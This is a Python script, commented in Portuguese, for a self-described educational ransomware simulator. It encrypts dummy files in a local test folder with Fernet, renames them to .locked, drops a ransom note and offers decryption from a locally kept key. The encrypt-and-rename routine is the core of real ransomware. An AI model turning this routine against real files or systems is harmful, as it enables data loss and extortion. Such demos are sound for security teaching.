"""
Ransomware SIMULADO - apenas educacional.
Atua exclusivamente na pasta ./test_files. Nao se propaga, nao persiste,
nao apaga arquivos e mantem a chave local para permitir a restauracao.
"""
from pathlib import Path
from cryptography.fernet import Fernet

BASE = Path(__file__).parent
ALVO = BASE / "test_files"
CHAVE = BASE / "chave.key"
RESGATE = ALVO / "LEIA_ISSO.txt"

def criar_arquivos():
    ALVO.mkdir(exist_ok=True)
    for i in range(1, 4):
        (ALVO / f"documento_{i}.txt").write_text(
            f"Conteudo confidencial de teste #{i}.\n", encoding="utf-8")
    print(f"[+] Arquivos de teste criados em {ALVO}")

def obter_chave():
    if CHAVE.exists():
        return CHAVE.read_bytes()
    chave = Fernet.generate_key()
    CHAVE.write_bytes(chave)
    return chave

def criptografar():
    ALVO.mkdir(exist_ok=True)
    f = Fernet(obter_chave())
    for arq in ALVO.glob("*.txt"):
        if arq.name == RESGATE.name:
            continue
        dados = arq.read_bytes()
        arq.write_bytes(f.encrypt(dados))
        arq.rename(arq.with_suffix(".locked"))
        print(f"[!] Criptografado: {arq.name} -> {arq.stem}.locked")
    RESGATE.write_text(
        "Seus arquivos foram simuladamente criptografados.\n"
        "Este e um exercicio educacional. Use a opcao 2 para restaurar.\n",
        encoding="utf-8")
    print("[!] Mensagem de resgate gerada.")

def descriptografar():
    f = Fernet(obter_chave())
    for arq in ALVO.glob("*.locked"):
        dados = f.decrypt(arq.read_bytes())
        destino = arq.with_suffix(".txt")
        destino.write_bytes(dados)
        arq.unlink()
        print(f"[+] Restaurado: {destino.name}")
    print("[+] Restauracao concluida.")

def menu():
    while True:
        print("\n=== Ransomware Simulado (educacional) ===")
        print("1 - Criar e criptografar arquivos")
        print("2 - Descriptografar")
        print("3 - Recriar arquivos de teste")
        print("0 - Sair")
        op = input("Escolha: ").strip()
        if op == "1":
            if not any(ALVO.glob("*.txt")):
                criar_arquivos()
            criptografar()
        elif op == "2":
            descriptografar()
        elif op == "3":
            criar_arquivos()
        elif op == "0":
            break

if __name__ == "__main__":
    menu()
